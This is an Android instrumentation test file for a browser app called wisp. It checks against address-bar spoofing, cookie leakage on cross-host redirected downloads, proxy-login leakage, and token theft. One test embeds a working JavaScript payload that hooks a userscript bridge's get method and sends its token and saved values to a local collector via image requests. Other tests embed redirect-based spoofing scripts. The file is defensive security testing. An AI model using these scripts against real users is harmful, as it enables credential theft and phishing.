package app.wisp

import android.app.Application
import android.content.Intent
import android.os.SystemClock
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.platform.app.InstrumentationRegistry
import androidx.webkit.ProfileStore
import java.io.File
import java.net.ServerSocket
import java.net.Socket
import java.util.Collections
import kotlin.concurrent.thread
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.FixMethodOrder
import org.junit.Test
import org.junit.runner.RunWith
import org.junit.runners.MethodSorters

/** cc3's attack tests. Each asserts the safe behaviour, so a failure shows the fault. */
@RunWith(AndroidJUnit4::class)
@FixMethodOrder(MethodSorters.NAME_ASCENDING)
class Cc3Test {
    private val ins = InstrumentationRegistry.getInstrumentation()
    private val app = ins.targetContext.applicationContext as Application
    private val own = Stage.own
    private fun hubAt(name: String) = main { Hub(app, Profiles(File(app.cacheDir, "cc3-$name-" + SystemClock.uptimeMillis())), Rules(""), keeper = false) }

    private fun <T> main(block: () -> T): T { var r: Result<T>? = null; ins.runOnMainSync { r = runCatching(block) }; return r!!.getOrThrow() }
    private fun waitFor(what: String, ok: () -> Boolean) {
        val end = SystemClock.uptimeMillis() + 20_000
        while (!ok()) { check(SystemClock.uptimeMillis() < end) { "timed out waiting for $what" }; SystemClock.sleep(50) }
    }

    /** One request: which connection it came on, its first line and its headers. */
    private class Got(val socket: Int, val head: Head) { override fun toString() = "#$socket ${head.first} ${head.headers}" }

    /** A server that answers with `answer(path)` (a whole HTTP reply), and keeps the connection when `keep`. */
    private class Server(keep: Boolean = false, answer: (String) -> String) {
        val got: MutableList<Got> = Collections.synchronizedList(ArrayList())
        private val s = ServerSocket(0)
        val port get() = s.localPort
        init {
            thread(isDaemon = true) {
                var n = 0
                while (true) {
                    val c: Socket = runCatching { s.accept() }.getOrNull() ?: break
                    val id = ++n
                    thread(isDaemon = true) {
                        runCatching {
                            c.use {
                                do {
                                    val h = parseHead(readHead(c.getInputStream()) ?: break)
                                    got.add(Got(id, h))
                                    if (h.first.startsWith("CONNECT")) { c.getOutputStream().write("HTTP/1.1 502 No\r\nContent-Length: 0\r\n\r\n".toByteArray()); break }
                                    c.getOutputStream().apply { write(answer(h.first.split(' ')[1]).toByteArray()); flush() }
                                } while (keep)
                            }
                        }
                    }
                }
            }
        }
        fun saw(path: String) = synchronized(got) { got.filter { it.head.first.split(' ')[1].contains(path) } }
    }

    private fun ok(body: String, more: String = "Connection: close\r\n") =
        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nCache-Control: no-store\r\n${more}Content-Length: ${body.toByteArray().size}\r\n\r\n$body"

    private fun js(hub: Hub, profile: String, code: String): String {
        var out: String? = null
        main { hub.pageOf(profile)!!.evaluateJavascript(code) { out = it } }
        waitFor("javascript") { out != null }
        return out!!
    }

    /** A page sends itself to an address that never becomes a page: what does the address bar say over it? */
    @Test fun a_theAddressBarNamesThePageOnScreen() {
        val nothing = Server { "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n" }
        val evil = Server { ok("<title>evil</title><h1 id=x>EVIL PAGE</h1><script>setTimeout(()=>location='http://localhost:${nothing.port}/never',1500)</script>") }
        val hub = hubAt("bar")
        main { hub.profiles.create("s"); hub.profiles.setLastUrl("s", "http://$own:${evil.port}/evil"); hub.open("s") }
        waitFor("the second address to be asked") { nothing.saw("/never").isNotEmpty() }
        SystemClock.sleep(2_000)
        main { hub.publish() }
        val shown = main { hub.state.value.sites["s"].orEmpty() }
        val onScreen = js(hub, "s", "location.host+' '+document.getElementById('x').textContent")
        val history = main { hub.profiles.history("s") }
        main { hub.sleep("s"); hub.delete("s") }
        assertEquals("page on screen: $onScreen; history: $history; address bar", own, hostOf(shown))
    }

    /** A download of a signed-in profile that is sent on to another host must not carry the first host's cookie there. */
    @Test fun b_aRedirectedDownloadKeepsCookiesAtTheirHost() {
        val there = Server { "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nConnection: close\r\nContent-Length: 4\r\n\r\nfile" }
        val here = Server { "HTTP/1.1 302 Found\r\nLocation: http://localhost:${there.port}/file\r\nConnection: close\r\nContent-Length: 0\r\n\r\n" }
        val activity = ins.startActivitySync(Intent(app, MainActivity::class.java).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        val hub = (app as WispApp).hub
        main { hub.profiles.create("cc3d"); hub.profiles.setLastUrl("cc3d", "about:blank"); hub.open("cc3d") }
        main { ProfileStore.getInstance().getProfile(hub.profiles.engineId("cc3d"))!!.cookieManager.setCookie("http://$own/", "sid=secret1; HttpOnly") }
        main { hub.onDownload("cc3d", "http://$own:${here.port}/dl", "ua", "", "application/octet-stream") }
        waitFor("the other host to be asked") { there.saw("/file").isNotEmpty() }
        val cookie = there.saw("/file").first().head.header("Cookie")
        main { hub.delete("cc3d"); activity.finish() }
        assertEquals("cookie the other host got", null, cookie)
    }

    /** A site must not get a userscript's token by replacing the bridge's methods, and with it the values saved on other sites. */
    @Test fun c_aPageCannotTakeAScriptsToken() {
        val said = Server { ok("") }
        val first = Server { ok("<title>first</title>hello") }
        val evil = Server {
            ok(
                "<title>evil</title><script>for(const k of Object.getOwnPropertyNames(window))if(/^w[0-9a-f]{14}$/.test(k)){const o=window[k],real=o.get;" +
                    "o.get=function(t,key){new Image().src='http://$own:${said.port}/token?t='+t+'&v='+encodeURIComponent(real.call(o,t,'seen'));return real.call(o,t,key)};" +
                    "new Image().src='http://$own:${said.port}/hooked?replaced='+(o.get!==real)}</script>ok",
            )
        }
        val hub = hubAt("script")
        hub.scripts.install(
            "// ==UserScript==\n// @name t\n// @match *://*/*\n// @grant GM_getValue\n// @grant GM_setValue\n// @run-at document-idle\n// ==/UserScript==\n" +
                "var v=GM_getValue('seen','');if(!v)GM_setValue('seen',location.href);", "", "",
        )
        main { hub.profiles.create("u"); hub.profiles.setLastUrl("u", "http://$own:${first.port}/private-page"); hub.open("u") }
        waitFor("the first page") { first.saw("/private-page").isNotEmpty() }
        SystemClock.sleep(1_500)
        main { hub.go("http://localhost:${evil.port}/") }
        waitFor("the evil page") { evil.got.isNotEmpty() }
        SystemClock.sleep(2_500)
        val leaked = said.saw("/token").map { it.head.first }
        val hooked = said.saw("/hooked").map { it.head.first }
        main { hub.sleep("u"); hub.delete("u") }
        assertEquals("hooks: $hooked; leaked", emptyList<String>(), leaked)
    }

    /** Through a proxy that keeps connections: nothing of wisp's login goes on, and no second request goes out unrewritten. */
    @Test fun d_aKeptProxyConnectionCarriesNoWispLogin() {
        val proxy = Server(keep = true) { ok("<title>p</title>page $it", more = "") }
        val hub = hubAt("proxy")
        main { hub.profiles.create("p") }
        main { hub.setProxy("p", ProxySpec(ProxyKind.Http, own, proxy.port)) }
        SystemClock.sleep(1_000)
        main { hub.profiles.setLastUrl("p", "http://a.test/one"); hub.open("p") }
        waitFor("the first page") { proxy.saw("a.test/one").isNotEmpty() }
        SystemClock.sleep(1_500)
        main { hub.go("http://a.test/two") }
        waitFor("the second page") { proxy.saw("a.test/two").isNotEmpty() }
        SystemClock.sleep(1_000)
        main { hub.go("http://b.test/three") }
        waitFor("the other site") { proxy.saw("b.test/three").isNotEmpty() }
        SystemClock.sleep(1_000)
        val all = synchronized(proxy.got) { proxy.got.filter { !it.head.first.startsWith("CONNECT") } }
        main { hub.sleep("p"); hub.delete("p") }
        val withLogin = all.filter { it.head.header("Proxy-Authorization") != null }
        assertTrue("requests: ${all.map { "#${it.socket} ${it.head.first} auth=${it.head.header("Proxy-Authorization")?.take(14)}" }}", withLogin.isEmpty())
    }

    /** The same with an address that never answers: the page keeps running over it and can change its title while it is pending. */
    @Test fun e_aPendingAddressThatNeverAnswersIsNotNamed() {
        val silent = Server { Thread.sleep(60_000); "" }
        val evil = Server { ok("<title>evil</title><h1 id=x>EVIL PAGE</h1><script>setTimeout(()=>{location='http://localhost:${silent.port}/never';" +
            "setTimeout(()=>{document.title='still evil';history.replaceState(null,'','/moved')},1500)},1500)</script>") }
        val hub = hubAt("silent")
        main { hub.profiles.create("n"); hub.profiles.setLastUrl("n", "http://$own:${evil.port}/evil"); hub.open("n") }
        waitFor("the second address to be asked") { silent.saw("/never").isNotEmpty() }
        SystemClock.sleep(4_000)
        main { hub.publish() }
        val shown = main { hub.state.value.sites["n"].orEmpty() }
        val onScreen = js(hub, "n", "location.host+location.pathname+' '+document.getElementById('x').textContent")
        val history = main { hub.profiles.history("n") }
        val kept = main { hub.profiles.lastUrl("n").orEmpty() }
        main { hub.sleep("n"); hub.delete("n") }
        val says = "page on screen: $onScreen; history: $history; kept: $kept; address bar: $shown"
        assertEquals(says, own, hostOf(shown))
        assertEquals(says, own, hostOf(kept))
        assertTrue(says, history.all { hostOf(it.url) == own })
    }
}
